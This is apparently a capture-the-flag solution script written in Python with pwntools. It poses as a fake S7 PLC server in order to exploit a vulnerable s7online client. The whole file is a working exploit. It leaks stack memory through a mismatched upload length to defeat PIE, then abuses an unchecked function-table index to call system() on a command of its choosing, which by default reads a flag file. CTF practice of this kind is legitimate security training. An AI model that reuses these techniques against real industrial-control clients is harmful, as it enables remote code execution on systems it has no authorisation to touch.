#!/usr/bin/env python3
# The Impostor's Answer - fake S7 PLC that exploits the s7online client.
#  1) OB1 upload: announce 0x1080 bytes, send 0 -> client hexdumps 0x1080 bytes of its
#     stack buffer (announced, not received) -> leak return address main+0x132a -> PIE base.
#  2) FB1 upload: block starting with 'p' is copied to g+0x40 and "listed"; opcode 'y'
#     indexes a function table g[idx] with an unchecked byte -> idx 9 = our block[8..16]
#     = system@plt, called with rdi = block+66 = command string.
import sys
from pwn import *

context.log_level = args.LOG or 'info'
BIN = './handout/the_impostors_answer/s7online'
CMD = args.CMD.encode() if args.CMD else b'cat /opt/s7/flag.txt'

if args.REMOTE:
    io = remote('ctf.schlisa.org', 32549)
else:
    io = process(['/opt/lib/ld-linux-x86-64.so.2', '--library-path', '/opt/lib', BIN])


def tpkt(payload):
    return b'\x03\x00' + p16(len(payload) + 4, endian='big') + payload


def recv_frame():
    hdr = io.recvn(4)
    assert hdr[:2] == b'\x03\x00', hdr
    ln = u16(hdr[2:], endian='big')
    return hdr + io.recvn(ln - 4)


ref = 0


def client_req():
    global ref
    f = recv_frame()
    ref = u16(f[11:13], endian='big')
    return f


def s7(rosctr, param, data=b''):
    hdr = b'\x32' + bytes([rosctr]) + b'\x00\x00' + p16(ref, endian='big') \
        + p16(len(param), endian='big') + p16(len(data), endian='big')
    if rosctr in (2, 3):
        hdr += b'\x00\x00'
    return tpkt(b'\x02\xf0\x80' + hdr + param + data)


def upload(announce, block):
    # Start upload
    client_req()
    digits = str(announce).zfill(4).encode()   # param length must exceed 11 -> >=3 digits
    io.send(s7(3, b'\x1d' + b'\x00' * 7 + bytes([len(digits)]) + digits))
    # Upload chunks
    off = 0
    while True:
        client_req()
        chunk = block[off:off + 0x200]
        io.send(s7(3, b'\x1e\x00', p16(len(chunk), endian='big') + b'\x00\x00' + chunk))
        off += len(chunk)
        if not chunk or off >= announce:
            break
    # End upload
    client_req()
    io.send(s7(2, b'\x1f'))
    line = io.recvline()
    log.info(line.decode(errors='replace').rstrip())
    data = b''
    for _ in range((announce + 15) // 16):
        row = io.recvline()
        hexpart = row[6:].split(b' |')[0]
        data += bytes.fromhex(hexpart.decode())
    return data


# COTP connect
recv_frame()
io.send(tpkt(bytes([0x11, 0xd0]) + b'\x00' * 16))
# Setup communication
client_req()
io.send(s7(3, b'\xf0\x00\x00\x01\x00\x01\x03\xc0'))
# Read SZL (userdata)
client_req()
szl_data = b'\xff\x09\x00\x24' + b'\x00' * 10 + b'IMPOSTOR'.ljust(20, b'\x00') + b'\x00' * 6
io.send(s7(7, b'\x00\x01\x12\x08\x12\x84\x01\x01\x00\x00\x00\x00', szl_data))
log.info(io.recvline().decode(errors='replace').rstrip())

# Stage 1: leak
ANN = 0x1080
dump = upload(ANN, b'')
open('leak_dump.bin', 'wb').write(dump)
base = None
for o in range(0, len(dump) - 7, 8):
    v = u64(dump[o:o + 8])
    # binary is started through ld.so, so it maps at 0x7f.. not 0x55..; ret addr sits at nptr+0x1048
    if o >= 0x1000 and v & 0xfff == 0x32a and v > 0x10000:
        base = v - 0x132a
        log.success('ret addr at nptr+%#x = %#x -> PIE base %#x' % (o, v, base))
        break
assert base is not None, 'no PIE leak'
system_plt = base + 0x1070

# Stage 2: function-table index -> system(cmd)
cmdz = CMD + b'\x00'
blk = bytearray(b'p'.ljust(max(0x60, 66 + len(cmdz)), b'\x00'))
blk[8:16] = p64(system_plt)
blk[64] = ord('y')
blk[65] = 88 + 9          # table index 9 -> g+0x48 == block+8
blk[66:66 + len(cmdz)] = cmdz
assert b'y' not in CMD  # later opcode bytes inside the string must not re-dispatch
upload(len(blk), bytes(blk))
out = io.recvall(timeout=5)
print(out.decode(errors='replace'))
